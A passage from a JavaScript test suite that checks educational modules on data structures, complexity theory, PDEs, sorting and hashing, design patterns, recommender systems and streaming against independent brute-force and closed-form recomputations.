  eq('fz mamdani fire', [e.fz, e.fire], [[0.4, 0.6, 0, 0, rd(5 / 7)], w.map(rd)]);
  close('fz centroid = area-centre', e.tip, w.reduce((s, x, k) => s + ar(x) * cen[k], 0) / w.reduce((s, x) => s + ar(x), 0), 0.01);
  close('fz larsen = sugeno', e.prod, w.reduce((s, x, k) => s + x * cen[k], 0) / w.reduce((s, x) => s + x, 0), 0.01); eq('fz mom', e.mom, 25);
}

// --- Advanced data structures: every heap drained by repeated delete-min must come out sorted, merge costs by an independent Huffman-with-dummies plan, AVL minimum nodes = F(h+2) − 1, Bloom formulas in closed form, and every string, stabbing, three-sided and range query checked against brute force over many queries ---
{
  const G = id => VCS.content[id].G().verify, D = VCS.ads, srt = a => a.slice().sort((x, y) => x - y), pop = n => n.toString(2).split('').filter(c => c === '1').length;
  const l = G('leftist-trees'), Ls = srt(D.LSEQ);
  eq('ads leftist', [l.root, l.insRoot, l.delMin, l.delRoot, l.n, l.ok], [Ls[0], Math.min(Ls[0], 4), Ls[0], Ls[1], D.LSEQ.length, [true, true, true]]);
  { let t = D.leftistBuild(D.LSEQ); const out = []; let ok = true; while (t) { const r = D.leftistDeleteMin(t); out.push(r.min); t = r.t; ok = ok && D.lCheck(t); } eq('ads leftist drains sorted', [out, ok], [Ls, true]); }
  const b = G('binomial-heaps'), Bs = srt(D.BSEQ), n1 = D.BSEQ.length - 1;
  eq('ads binomial', [b.min, b.min2, b.combines, b.roots.map(r => r[1]), b.roots.map(r => r[2]), b.combines2], [Bs[0], Bs[1], n1 - pop(n1), [0, 1, 2, 3].filter(d => (n1 >> d) & 1), [0, 1, 2, 3].filter(d => (n1 >> d) & 1).map(d => 2 ** d), 2 - pop(n1 - 1)]);
  { let H = D.binomialBuild(D.BSEQ); const out = []; while (H.length) { const r = D.binomialRemoveMin(H); out.push(r.min); H = r.roots; } eq('ads binomial drains sorted', out, Bs); }
  const f = G('fibonacci-heaps'), F0 = D.fibExample(), keys0 = D.fKeys(F0), keys1 = srt(keys0.map(k => k === 23 ? 3 : k));
  eq('ads fibonacci', [f.cuts, f.min, f.n, f.ordered, new Set(f.roots2.map(r => r[1])).size === f.roots2.length], [3, keys1[0], keys1.length - 1, true, true]);
  { let R = D.fibDecrease(F0, 23, 3).roots; const out = []; while (R.length) { const r = D.fibDeleteMin(R); out.push(r.min); R = r.roots; if (!D.heapOrdered(R)) break; } eq('ads fibonacci drains sorted', out, keys1); }
  const p = G('pairing-heaps'), Ps = srt(D.PSEQ);
  eq('ads pairing', [p.root, p.min, p.root2, p.pass1.length], [Ps[0], Ps[0], Ps[1], Math.ceil(p.kids.length / 2)]);
  { let h = D.pairingBuild(D.PSEQ).h; const out = []; while (h) { const r = D.pairingRemoveMin(h); out.push(r.min); h = r.h; } eq('ads pairing drains sorted', out, Ps); }
  const v = G('interval-heaps'), Is = srt(D.IVSEQ), flat = H => srt(H.flat());
  eq('ads interval heap', [v.dmin, v.dmax, flat(v.afterMin), flat(v.afterMax), flat(v.ins1), v.valid], [Is[0], Is[Is.length - 1], Is.slice(1), Is.slice(0, -1), srt(D.IVSEQ.concat([1])), [true, true, true, true]]);
  { const H = D.ivBuild(D.IVSEQ), lo = [], hi = []; let ok = true; while (H.length) { lo.push(D.ivDeleteMin(H).min); ok = ok && D.ivValid(H); if (H.length) { hi.push(D.ivDeleteMax(H).max); ok = ok && D.ivValid(H); } } eq('ads interval heap drains from both ends', [lo.concat(hi.reverse()), ok], [Is, true]); }
  const x = G('external-sorting-loser-trees');
  const plan = k => { const q = D.RUNS.slice(), dum = (k - 1 - (q.length - 1) % (k - 1)) % (k - 1); for (let i = 0; i < dum; i++) q.push(0); let moved = 0; while (q.length > 1) { q.sort((a, c) => a - c); const s = q.splice(0, k).reduce((a, c) => a + c, 0); moved += s; q.push(s); } const io = 2 * moved / 100; return [dum, moved, io, moved * Math.ceil(Math.log2(k)), io * 10 + moved / 100]; };
  eq('ads merge plans', [x.m4, x.m2, x.m3], [plan(4), plan(2).slice(1), plan(3)]);
  eq('ads loser tree', [x.out, x.first], [srt([3, 9, 14, 5, 6, 20, 1, 12, 18, 7, 8, 10]), [2, 1]]);
  const a = G('avl-trees'), fib = h => { let u = 0, w = 1; for (let i = 0; i < h; i++) [u, w] = [w, u + w]; return u; };
  eq('ads avl', [a.inorder, a.ok, a.N, a.h <= 1.44 * Math.log2(D.AVLSEQ.length + 2)], [srt(D.AVLSEQ), true, [1, 2, 3, 4, 5, 6].map(h => fib(h + 2) - 1), true]);
  { const rnd = (() => { let s = 7; return () => (s = (s * 1103515245 + 12345) % 2147483648) / 2147483648; })(); let ok = true; for (let t = 0; t < 40; t++) { const ks = [...new Set(Array.from({ length: 30 }, () => Math.floor(rnd() * 100)))], r = D.avlBuild(ks).t; ok = ok && D.avlOk(r) && D.inorder(r).join() === srt(ks).join(); } eq('ads avl random inserts stay balanced', ok, true); }
  const bl = G('bloom-filters'), bits = bl.bits.split('').map(Number);
  eq('ads bloom', [bl.members, bl.set, bl.top, bl.dog, bl.m], [true, bits.filter(Boolean).length, D.bHashes('top', 32, 3).every(i => bits[i]), D.bHashes('dog', 32, 3).every(i => bits[i]), Math.ceil(1000 * Math.log(100) / Math.LN2 ** 2)]);
  close('ads bloom fp rate', bl.p1, (1 - Math.exp(-0.7)) ** 7, 1e-5); close('ads bloom k*', bl.k, 10 * Math.log(2), 1e-3);
  const s = G('tries-suffix-trees'), S = D.STR, occ = q => { const o = []; for (let i = 0; i + q.length <= S.length; i++) if (S.startsWith(q, i)) o.push(i); return o; };
  { const t = D.suffixTree(S), subs = new Set(); for (let i = 0; i < S.length; i++) for (let j = i + 1; j <= S.length; j++) subs.add(S.slice(i, j)); let ok = true; subs.forEach(q => { ok = ok && JSON.stringify(D.stFind(t, q)) === JSON.stringify(occ(q)); }); ['aa', 'bbb', 'aba', 'ba$', 'c'].forEach(q => { ok = ok && D.stFind(t, q) === null; }); eq('ads suffix tree finds every substring', ok, true); }
  eq('ads suffix tree', [s.leaves, s.nodes <= 2 * S.length - 1, s.ab, s.b, s.lrs, s.sa], [S.length, true, occ('ab'), occ('b'), 'ab', Array.from({ length: S.length }, (_, i) => i).sort((i, j) => S.slice(i) < S.slice(j) ? -1 : 1)]);
  const g = G('segment-interval-trees'), brute = q => D.SEGS.filter(([, lo, hi]) => lo <= q && q < hi).map(z => z[0]).sort();
  eq('ads stab 7', [g.stab7, g.iv7, g.stab13], [brute(7), brute(7), brute(13)]);
  { const T = D.segTree(0, 16); D.SEGS.forEach(([nm, lo, hi]) => D.segInsert(T, lo, hi, nm)); const it = D.ivTree(D.SEGS); let ok = true; for (let q = 0.5; q < 16; q += 1) ok = ok && D.segStab(T, q).sort().join() === brute(q).join() && D.ivStab(it, q).sort().join() === brute(q).join(); eq('ads stabbing = brute force for all x', ok, true); }
  { const h = []; D.segInsert(D.segTree(0, 16), 3, 11, 'B', h); const len = h.reduce((z, [lo, hi]) => z + hi - lo, 0); eq('ads canonical cover of B tiles [3,11)', [len, h.every((c, i) => !i || h[i - 1][1] === c[0]), h[0][0], h[h.length - 1][1]], [8, true, 3, 11]); }
  const ps = G('priority-search-trees'), P = D.PTS;
  { let t = null; P.forEach(z => { t = D.pstInsert(t, z); }); const heap = n => !n || [n.l, n.r].every(c => !c || (c.p[1] >= n.p[1] && heap(c))); let ok = heap(t); for (let xl = 0; xl < 64; xl += 7) for (let xr = xl; xr < 64; xr += 9) for (let yt = 0; yt < 64; yt += 5) ok = ok && D.pstQuery(t, xl, xr, yt).map(z => z.join()).sort().join('|') === P.filter(([px, py]) => px >= xl && px <= xr && py <= yt).map(z => z.join()).sort().join('|'); eq('ads pst heap + all 3-sided queries = brute force', ok, true); }
  eq('ads pst', [ps.root, ps.res, ps.afterDel], [P.reduce((m, z) => z[1] < m[1] ? z : m), ps.brute, [7, 44]]);
  const k = G('kd-quad-r-trees');
  { const t = D.kd(D.KDP); let ok = true; for (let x0 = 0; x0 < 10; x0++) for (let y0 = 0; y0 < 10; y0 += 2) for (let w = 1; w < 6; w += 2) { const bx = [x0, x0 + w, y0, y0 + w + 1]; ok = ok && D.kdRange(t, bx).map(z => z.join()).sort().join('|') === D.KDP.filter(([px, py]) => px >= bx[0] && px <= bx[1] && py >= bx[2] && py <= bx[3]).map(z => z.join()).sort().join('|'); } eq('ads kd range = brute force', [ok, k.res], [true, k.brute]); }
  { const R = D.RECTS.map(r => r[1]), ar = r => (r[2] - r[0]) * (r[3] - r[1]); let best = -1; for (let i = 0; i < R.length; i++) for (let j = i + 1; j < R.length; j++) { const c = [Math.min(R[i][0], R[j][0]), Math.min(R[i][1], R[j][1]), Math.max(R[i][2], R[j][2]), Math.max(R[i][3], R[j][3])]; best = Math.max(best, ar(c) - ar(R[i]) - ar(R[j])); }
    eq('ads quadratic split', [k.waste, k.groups.flat().sort().join(''), k.groups.every(gr => gr.length >= 2)], [best, 'abcdef', true]); }
}

// --- Complexity: search vs certificate counts recomputed, DPLL answers and models checked against truth tables, 3-CNF splitting equisatisfiable, 3-SAT → IS and 3-SAT → subset sum preserve the answer on random formulas (brute-force α(G) and subset counts written here independently), DP vs enumeration, and approximation ratios within their proven bounds over many random instances ---
{
  const G = id => VCS.content[id].G().verify, X = VCS.cx;
  const sat = (F, a) => F.every(c => c.some(l => (l > 0) === a[Math.abs(l)]));
  const asgs = n => Array.from({ length: 1 << n }, (_, m) => { const a = {}; for (let i = 1; i <= n; i++) a[i] = !!((m >> (n - i)) & 1); return a; });
  const p = G('p-np-classes'); let leaf = 0, first = 0; for (let m = 0; m < 32; m++) { const pick = [0, 1, 2, 3, 4].filter(i => !((m >> (4 - i)) & 1)); leaf++; if (!first && pick.reduce((s, i) => s + X.SS[i], 0) === X.SS_T) first = leaf; }
  eq('cx search order + certificate', [p.first, p.total, p.sum, p.ok], [first, 32, X.SS_T, true]);
  eq('cx hour budgets', [p.budget[2], p.budget[3], p.budget[4], p.fast[4]], [Math.floor(Math.sqrt(3.6e12)), Math.floor(Math.cbrt(3.6e12) + 1e-9), Math.floor(Math.log2(3.6e12)), Math.floor(Math.log2(3.6e15))]);
  eq('cx ham certificates', [p.hg, p.hb], [true, [2, 4]]);
  const s = G('sat-dpll'), F = X.DPLL_F, a = {}; s.asg.forEach((v, i) => { a[i + 1] = v; });
  eq('cx dpll model + counts', [sat(F, a), s.count, s.unsat, s.conflicts], [true, asgs(4).filter(z => sat(F, z)).length, asgs(2).some(z => sat(X.UNSAT_F, z)), 2]);
  { let ok = true; asgs(5).forEach(z => { const orig = [1, 2, 3, 4, 5].some(i => z[i]); const ext = [[false, false], [false, true], [true, false], [true, true]].some(([u, w]) => sat(s.t3, Object.assign({}, z, { 6: u, 7: w }))); ok = ok && orig === ext; }); eq('cx 3-CNF split is equisatisfiable', [ok, s.t3.length], [true, 3]); }
  { let ok = true; for (let t = 0; t < 150; t++) { const n = 3 + t % 4, F2 = X.random3SAT(n, 2 + t % 20, 500 + t), d = X.dpll(F2, n, { pure: t % 2 === 0 }), truth = asgs(n).some(z => sat(F2, z)); ok = ok && d.sat === truth && (!d.sat || sat(F2, Object.assign(asgs(n)[0], d.asg))); } eq('cx dpll = truth table on 150 random formulas', ok, true); }
  const r = G('np-reductions');
  eq('cx 3SAT→IS sizes', [r.n, r.tri, r.e, r.vc, r.gc, r.ind, r.back, r.cover, r.clique], [12, 12, 24, 8, 66 - 24, true, true, true, true]);
  { let ok = true; for (let t = 0; t < 40; t++) { const F2 = X.random3SAT(3, 2 + t % 4, 900 + t), Gr = X.sat2is(F2), n = Gr.V.length; let alpha = 0; for (let m = 0; m < 1 << n; m++) { let c = 0, good = true; for (let u = 0; u < n && good; u++) if ((m >> u) & 1) { c++; for (const [x, y] of Gr.E) if ((x === u && ((m >> y) & 1)) || (y === u && ((m >> x) & 1))) { good = false; break; } } if (good) alpha = Math.max(alpha, c); } ok = ok && (alpha >= F2.length) === asgs(3).some(z => sat(F2, z)); } eq('cx 3SAT satisfiable ⇔ α(G) ≥ k (40 formulas)', ok, true); }
  const c = G('np-complete-problems');
  eq('cx subset-sum reduction', [c.rows, c.digits, c.target, c.sum, Math.max(...c.colMax) <= 5], [14, 7, 1113333, 1113333, true]);
  { let ok = true; for (let t = 0; t < 30; t++) { const F2 = X.random3SAT(3, 2 + t % 3, 1300 + t), R = X.sat2subset(F2, 3), vals = R.rows.map(z => z.v); let hit = false; for (let m = 0; m < 1 << vals.length && !hit; m++) { let sm = 0; for (let i = 0; i < vals.length; i++) if ((m >> i) & 1) sm += vals[i]; hit = sm === R.target; } ok = ok && hit === asgs(3).some(z => sat(F2, z)); } eq('cx 3SAT satisfiable ⇔ subset hits T (30 formulas)', ok, true); }
  { let ok = true; for (let T = 0; T <= 40; T++) { let hit = false; for (let m = 0; m < 32; m++) { let sm = 0; for (let i = 0; i < 5; i++) if ((m >> i) & 1) sm += X.SS[i]; if (sm === T) hit = true; } ok = ok && X.subsetDP(X.SS, T).ok === hit; } eq('cx subset DP = enumeration, T = 0..40', [ok, c.dpOk, c.dpPick.reduce((sm, i) => sm + X.SS[i], 0), c.cells], [true, true, X.SS_T, 6 * 18]); }
  const ap = G('approximation-algorithms');
  eq('cx vertex cover 2-approx', [ap.mv, ap.m, ap.opt, ap.isCover, ap.mv <= 2 * ap.opt, ap.opt >= ap.m], [2 * ap.m, 4, 5, true, true, true]);
  eq('cx greedy set cover', [ap.sc, ap.so], [3, 2]);
  eq('cx double tree on example', [ap.mst <= ap.op, ap.dt <= ap.walk + 1e-9, Math.abs(ap.walk - 2 * ap.mst) < 1e-3, ap.dt <= 2 * ap.op, ap.op <= ap.to + 1e-9, ap.to <= ap.nn + 1e-9], [true, true, true, true, true, true]);
  { let ok = true; for (let sd = 1; sd <= 25; sd++) { const P = X.randPts(7, sd), o = X.optTour(P), dt = X.doubleTree(P); let best = Infinity; const perm = (arr, k) => { if (k === arr.length) { const t = [0, ...arr]; best = Math.min(best, t.reduce((sm, v, i) => sm + Math.hypot(P[v][0] - P[t[(i + 1) % t.length]][0], P[v][1] - P[t[(i + 1) % t.length]][1]), 0)); return; } for (let i = k; i < arr.length; i++) { [arr[k], arr[i]] = [arr[i], arr[k]]; perm(arr, k + 1); [arr[k], arr[i]] = [arr[i], arr[k]]; } }; perm([1, 2, 3, 4, 5, 6], 0); ok = ok && Math.abs(o.len - best) < 1e-9 && dt.mst.w <= best + 1e-9 && dt.len <= 2 * best + 1e-9 && new Set(dt.tour).size === 7; } eq('cx metric TSP: MST ≤ OPT, tour ≤ 2·OPT (25 layouts)', ok, true); }
  { let ok = true; for (let t = 0; t < 30; t++) { const r2 = X.rng(40 + t), n = 7, E = []; for (let u = 0; u < n; u++) for (let v = u + 1; v < n; v++) if (r2() < 0.4) E.push([u, v]); const mvc = X.matchingVC(n, E); let opt = n; for (let m = 0; m < 1 << n; m++) { const S = [...Array(n).keys()].filter(i => (m >> i) & 1); if (E.every(([u, v]) => S.includes(u) || S.includes(v))) opt = Math.min(opt, S.length); } ok = ok && X.isCover(E, mvc.cover) && mvc.cover.length <= 2 * opt; } eq('cx matching cover ≤ 2·OPT (30 graphs)', ok, true); }
}

// --- Partial differential equations: Fourier coefficients against closed forms, mean-square errors from Parseval tails, the Wilbraham–Gibbs constant, classification by hand, heat and wave schemes rerun here independently and compared with exact series, tridiagonal solves multiplied back, and the plate solution checked by superposing its four rotations ---
{
  const G = id => VCS.content[id].G().verify, D = VCS.pde, PI = Math.PI;
  const fs = G('fourier-series');
  eq('pde square b1..b5', fs.b.map(v => +v.toFixed(4)), [1, 2, 3, 4, 5].map(n => +(n % 2 ? 4 / (n * PI) : 0).toFixed(4)));
  close('pde S5(π/2)', fs.s5, 4 / PI * (1 - 1 / 3 + 1 / 5), 1e-5); close('pde jump average', fs.j0, 0, 1e-9);
  { let si = 0; const N = 20000; for (let k = 0; k < N; k++) { const t = (k + 0.5) * PI / N; si += Math.sin(t) / t * PI / N; } close('pde Gibbs peak → (2/π)Si(π)', fs.peak, 2 / PI * si, 2e-3); }
  close('pde Parseval square', fs.lhs, 2, 2e-3);
  { let t1 = 0, t2 = 0; for (let n = 7; n < 400001; n += 2) { t1 += 16 / (n * n * PI * PI); t2 += 16 / (PI * PI * n ** 4); } close('pde MSE square = ½ Parseval tail', fs.m1, t1 / 2, 2e-3); close('pde MSE triangle = ½ tail', fs.m2, t2 / 2, 1e-5); }
  const cs = G('pde-classification-separation');
  eq('pde classification', [cs.types, cs.D, cs.slopes], [['parabolic', 'hyperbolic', 'elliptic', 'elliptic', 'hyperbolic', 'parabolic'], [0, 4, -4, -4, 4, 0], [3, 1]]);
  eq('pde tent sine coefficients', cs.b.map(v => +v.toFixed(3)), [1, 2, 3, 5].map(n => +(800 * Math.sin(n * PI / 2) / (n * n * PI * PI)).toFixed(3)));
  { let u = 0; for (let n = 1; n < 400; n++) u += 800 * Math.sin(n * PI / 2) / (n * n * PI * PI) * Math.exp(-n * n * PI * PI * 0.1) * Math.sin(n * PI / 2); close('pde u(½, 0.1) series', cs.u, u, 1e-4); }
  const he = G('heat-equation');
  { const ftcs = (r, K) => { let u = Array.from({ length: 11 }, (_, i) => 100 * (1 - Math.abs(2 * i / 10 - 1))); for (let k = 0; k < K; k++) u = u.map((v, i) => i === 0 || i === 10 ? 0 : v + r * (u[i - 1] - 2 * v + u[i + 1])); return u[5]; };
    close('pde FTCS rerun r = 0.25', ftcs(0.25, 40), he.a, 1e-4); close('pde FTCS rerun r = 0.5', ftcs(0.5, 40), he.b, 1e-4); eq('pde FTCS rerun r = 0.6 blows up', Math.abs(ftcs(0.6, 40)) > 1e4 && he.blow, true); }
  eq('pde FTCS within 0.5 of exact when r ≤ ½', [Math.abs(he.a - he.e1) < 0.5, Math.abs(he.b - he.e2) < 0.5, Math.abs(he.cn - he.e4) < 0.1, he.be > he.cn, he.g], [true, true, true, true, -1.4]);
  { const n = 9, a = [0], b = [], c = [], d = []; const rnd = (() => { let s = 3; return () => (s = (s * 1103515245 + 12345) % 2147483648) / 2147483648; })(); for (let i = 0; i < n; i++) { if (i) a.push(-rnd()); b.push(3 + rnd()); c.push(i < n - 1 ? -rnd() : 0); d.push(rnd() * 10); } const x = D.thomas(a, b, c, d); let err = 0; for (let i = 0; i < n; i++) err = Math.max(err, Math.abs((i ? a[i] * x[i - 1] : 0) + b[i] * x[i] + (i < n - 1 ? c[i] * x[i + 1] : 0) - d[i])); close('pde Thomas solve residual', err, 0, 1e-10); }
  const wv = G('wave-equation');
  eq('pde d’Alembert at t = 1 (mirror, inverted)', [+wv.u07.toFixed(5), +wv.u03.toFixed(5)], [-1, +(-(0.3 / 0.7)).toFixed(5)]);
  eq('pde pluck coefficients by quadrature', wv.A.map(v => +v.toFixed(4)), [1, 2, 3, 4, 5, 6].map(n => { let s = 0; const M = 6000; for (let k = 0; k < M; k++) { const x = (k + 0.5) / M; s += 2 * (x <= 0.3 ? x / 0.3 : (1 - x) / 0.7) * Math.sin(n * PI * x) / M; } return +s.toFixed(4); }));
  { let tot = 0, e1 = 0; for (let n = 1; n < 200000; n++) { const A = 2 * Math.sin(n * PI * 0.3) / (n * n * PI * PI * 0.21), e = n * n * A * A; tot += e; if (n === 1) e1 = e; } close('pde fundamental energy share', wv.e1, e1 / tot, 2e-4); }
  eq('pde leapfrog C = 1 exact, C = 1.1 unstable', [wv.err1 < 1e-12, wv.blow, wv.errh > 0 && wv.errh < 0.2], [true, true, true]);
  const lp = G('laplace-equation');
  close('pde Jacobi centre', lp.jc, 25, 0.01); close('pde SOR centre', lp.sc, 25, 0.01); eq('pde plate solvers', [lp.sit < lp.git && lp.git < lp.jit, Math.abs(lp.f75 - lp.e75) < 0.15, lp.res < 1e-5], [true, true, true]);
  close('pde ω_opt', lp.w, 2 / (1 + Math.sin(PI / 10)), 1e-6); close('pde exact centre', lp.ex, 25, 1e-6);
  { let ok = true; [[0.2, 0.3], [0.5, 0.5], [0.7, 0.15], [0.33, 0.81]].forEach(([x, y]) => { const s = D.laplaceExact(x, y) + D.laplaceExact(x, 1 - y) + D.laplaceExact(y, 1 - x) + D.laplaceExact(y, x); ok = ok && Math.abs(s - 100) < 1e-3; }); eq('pde four rotated plates sum to 100', ok, true); }
}

// --- Sorting & hashing: every sort’s output against Array.sort, insertion-sort comparisons recounted from inversions, the decision-tree bound from a direct log-factorial sum, quicksort’s quadratic case, stability, counting/radix/bucket outputs rebuilt independently, linear-probing tables replayed by hand, and probe measurements against the textbook formulas ---
{
  const G = id => VCS.content[id].G().verify, SH = VCS.sh;
  const cs = G('comparison-sorting'), D = SH.DATA, sorted = D.slice().sort((a, b) => a - b).join(',');
  eq('sort outputs all sorted', cs.out, [sorted, sorted, sorted, sorted]);
  { let c = 0; for (let i = 1; i < D.length; i++) { const big = D.slice(0, i).filter(v => v > D[i]).length; c += big + (big < i ? 1 : 0); } eq('insertion comparisons = inversions + stops', cs.cmp[0], c); }
  eq('merge comparisons within [n/2·log n, n log n − n + 1]', cs.cmp[1] >= 12 && cs.cmp[1] <= 17, true);
  { let s = 0; for (let k = 2; k <= 1024; k++) s += Math.log2(k); eq('⌈log₂ 8!⌉ and ⌈log₂ 1024!⌉', [cs.lb, cs.lb1024], [Math.ceil(Math.log2(40320)), Math.ceil(s)]); }
  eq('quicksort sorted input = n(n−1)/2', cs.srt, 256 * 255 / 2);
  close('insertion average ≈ n(n−1)/4 + n', cs.av[0] / (1024 * 1023 / 4 + 1024), 1, 0.03);
  eq('merge and quick above the bound', [cs.av[1] >= cs.lb1024, cs.av[2] >= cs.lb1024, cs.av[3] >= cs.lb1024], [true, true, true]);
  eq('stability insertion/merge/quick/heap', cs.st, [true, true, false, false]);
  const lt = G('linear-time-sorting'), CD = SH.CDATA;
  { const cnt = [0, 0, 0, 0, 0]; CD.forEach(v => cnt[v]++); const pre = cnt.map((_, i) => cnt.slice(0, i + 1).reduce((a, b) => a + b, 0)); eq('counting counts / prefix / output', [lt.counts, lt.prefix, lt.out], [cnt, pre, CD.slice().sort((a, b) => a - b)]); }
  { let cur = SH.RDATA.slice(); const ps = []; for (let e = 1; e <= 100; e *= 10) { cur = cur.map((v, i) => [Math.floor(v / e) % 10, i, v]).sort((a, b) => a[0] - b[0] || a[1] - b[1]).map(x => x[2]); ps.push(cur.slice()); } eq('radix passes (stable sort by digit)', lt.passes, ps); }
  eq('radix base 16 passes / bucket output', [lt.d16, lt.bout.join(',')], [(802).toString(16).length, SH.BDATA.slice().sort((a, b) => a - b).join(',')]);
  const ht = G('hash-tables'), K = SH.HKEYS;
  eq('hash home slots', ht.home, K.map(k => k % 11));
  { const T = Array(11).fill(null); let tot = 0; K.forEach(k => { let p = k % 11, c = 1; while (T[p] !== null) { p = (p + 1) % 11; c++; } T[p] = k; tot += c; }); eq('linear probing table replayed', [ht.lin, ht.lt], [T, tot]); }
  { const ch = Array.from({ length: 11 }, () => []); K.forEach(k => ch[k % 11].push(k)); eq('chaining longest / avg successful', [ht.maxLen, ht.chS], [Math.max(...ch.map(c => c.length)), +(ch.reduce((s, c) => s + c.length * (c.length + 1) / 2, 0) / K.length).toFixed(4)]); }
  eq('linear probing forms one run of 9', ht.runs, [9]);
  eq('doubling: 6 resizes, capacity 256, copies 3+6+…+96', ht.rs, [6, 256, 3 + 6 + 12 + 24 + 48 + 96]);
  close('linear probing unsuccessful vs ½(1 + 1/(1−α)²)', ht.ms[0] / 8.5, 1, 0.3); close('double hashing unsuccessful vs 1/(1−α)', ht.md[0] / 4, 1, 0.1); close('double hashing successful vs (1/α) ln 1/(1−α)', ht.md[1] / ((1 / 0.75) * Math.log(4)), 1, 0.1);
}

// --- Design principles & patterns: LCOM4 groups rebuilt by hand, polymorphic areas against closed forms, the Liskov contract, stub counts, instability and main-sequence distance recomputed, every pattern’s output (prices, sizes, call counts, cache hits, notification counts, undo/redo stacks, workflow rejections, approvals) checked independently ---
{
  const G = id => VCS.content[id].G().verify, DPx = VCS.dpat;
  const sp = G('solid-principles'), PI = Math.PI;
  eq('SOLID LCOM4 3 → parts 1,1,1', [sp.lcom, sp.parts], [3, [1, 1, 1]]);
  close('OCP total area', sp.t0, PI * 2.25 + 10 + 6, 1e-4); close('OCP total area with hexagon', sp.t1, PI * 2.25 + 16 + 6 * Math.sqrt(3), 1e-4);
  eq('LSP areas / ISP stubs / D before→after / I of abstraction and detail', [sp.lsp, sp.stubs, sp.d0, sp.d1, sp.ia], [[20, 16], 3 + 1 + 0 + 3, 1, 0, [0, 1]]);
  const cp = G('creational-structural-patterns');
  close('factory hexagon area', cp.hex, 3 * Math.sqrt(3) / 2, 1e-4);
  eq('builder URL and errors', [cp.okUrl, cp.bad], ['https://api.example.com/orders?status=open', 2]);
  eq('singleton / prototype', [cp.sg, cp.pr], [[5, 1], [2, 1]]);
  eq('adapter 98.6 °F', cp.c, 37); close('decorator cost', cp.cost, 2.5 + 0.4 + 0.6 + 0.75, 1e-9);
  eq('composite size / files', [cp.size, cp.files], [42 + 18 + 9 + 14 + 25 + 6 + 120, 7]);
  { const reqs = ['oslo', 'lima', 'oslo', 'cairo', 'lima', 'oslo', 'perth', 'cairo', 'oslo', 'lima'], d = new Set(reqs).size; eq('facade calls / proxy real & hits', [cp.fa, cp.px], [7, [d, reqs.length - d]]); }
  const bp = G('behavioural-patterns');
  eq('strategy quotes', bp.q, DPx.PARCELS.map(p => [6, +(2 + 1.5 * p.kg).toFixed(2), +(1 + 0.04 * p.km).toFixed(2), +(5 + 1.2 * p.kg + 0.05 * p.km).toFixed(2)]));
  eq('strategy cheapest', bp.best, DPx.PARCELS.map(p => { const c = { flat: 6, weight: 2 + 1.5 * p.kg, distance: 1 + 0.04 * p.km }; return Object.keys(c).reduce((a, b) => c[b] < c[a] ? b : a); }));
  eq('observer notifications / alarm', [bp.sent, bp.alarm], [2 + 2 + 3 + 2, [36]]);
  eq('command final text / stacks after two undos', [bp.text, bp.stacks], ['Hello!', [3, 1]]);
  eq('state final / rejected', [bp.final, bp.rej], ['Archived', 3]);
  eq('template CSV / JSON kept', [bp.csv, bp.json], [3, 2]);
  eq('lazy iterator first 3', bp.it, [50, 30, 70, 20, 40, 60, 80, 35, 45, 65].sort((a, b) => a - b).slice(0, 3));
  eq('approval chain', bp.chain, [120, 800, 5000, 12000, 75000].map(a => a <= 500 ? 'Team lead' : a <= 5000 ? 'Manager' : a <= 50000 ? 'Director' : 'Board'));
}

// --- Recommender systems: Pearson and cosine recomputed by hand, the user-based prediction formula replayed, item predictions checked against the user's own ratings, baselines ordered, SGD beating biases, the overfit gap, ALS improving, NDCG and precision recomputed for a hand list ---
{
  const G = id => VCS.content[id].G().verify, RC = VCS.rec, M = RC.M;
  const cf = G('collaborative-filtering');
  { const pear = (a, b) => { const k = a.map((_, j) => j).filter(j => a[j] && b[j]), ma = a.filter(x => x).reduce((s, x) => s + x, 0) / a.filter(x => x).length, mb = b.filter(x => x).reduce((s, x) => s + x, 0) / b.filter(x => x).length; let s = 0, x2 = 0, y2 = 0; k.forEach(j => { s += (a[j] - ma) * (b[j] - mb); x2 += (a[j] - ma) ** 2; y2 += (b[j] - mb) ** 2; }); return s / Math.sqrt(x2 * y2); };
    eq('CF Pearson with U6', cf.sims, M.map(r => +pear(M[5], r).toFixed(4))); }
  close('CF cosine U1–U3', cf.cos13, (5 * 1 + 4 * 2 + 1 * 5 + 4 * 1) / Math.sqrt((25 + 16 + 1 + 16) * (1 + 4 + 25 + 1)), 1e-4);
  { const mean = r => r.filter(x => x).reduce((a, b) => a + b, 0) / r.filter(x => x).length, m6 = mean(M[5]);
    const hand = i => { const nb = [0, 1, 2, 3, 4].filter(v => M[v][i] && cf.sims[v] > 0).sort((a, b) => cf.sims[b] - cf.sims[a]).slice(0, 2); const v = m6 + nb.reduce((t, x) => t + cf.sims[x] * (M[x][i] - mean(M[x])), 0) / nb.reduce((t, x) => t + cf.sims[x], 0); return +Math.min(5, Math.max(1, v)).toFixed(2); };
    eq('CF U6 user-based predictions by hand', cf.ub.map(v => +v.toFixed(2)), [1, 4, 5].map(hand)); eq('CF Deep Reef clipped to 1', cf.ub[1], 1); }
  eq('CF item-based within U6’s own rating range', cf.ib.every(v => v >= 1 && v <= 5), true);
  const mf = G('matrix-factorisation-recsys');
  eq('MF split sizes / density 25 %', [mf.n[0] + mf.n[1], Math.round((mf.n[0] + mf.n[1]) / 7200 * 100)], [1808, 25]);
  eq('MF beats biases beats global mean', [mf.rm < mf.rb, mf.rb < mf.rg], [true, true]);
  eq('MF overfit gap (train ≪ test, test worse than regularised)', [mf.tr0 < 0.2, mf.te0 > mf.rm], [true, true]);
  eq('ALS improves each run and ends below biases', [mf.als[9] < mf.als[0], mf.als[9] < mf.rb], [true, true]);
  eq('ranking NDCG: MF > biases > random', [mf.nd[0] > mf.nd[1], mf.nd[1] > mf.nd[2]], [true, true]);
  close('NDCG@5 by hand', mf.ex[2], (1 / Math.log2(3) + 1 / Math.log2(6)) / (1 + 1 / Math.log2(3) + 0.5), 1e-9); eq('P@5 / R@5', [mf.ex[0], +mf.ex[1].toFixed(4)], [0.4, 0.6667]);
}

// --- Streaming & lakehouse: window counts recounted from raw events, watermark drops re-derived by hand, micro-batch replay arithmetic, snapshot row counts recomputed from the log, skipping and compaction formulas, DAG critical path, staging clean-up and incremental row totals ---
{
  const G = id => VCS.content[id].G().verify, S = VCS.strm, LK = VCS.lake;
  const sp = G('stream-processing');
  eq('stream event-time counts', sp.truth, [0, 10, 20].map(s => S.EV.filter(e => e.et >= s && e.et < s + 10).length));
  eq('stream counts sum to 16', [sp.truth.reduce((a, b) => a + b, 0), sp.proc.reduce((a, b) => a + b, 0)], [16, 16]);
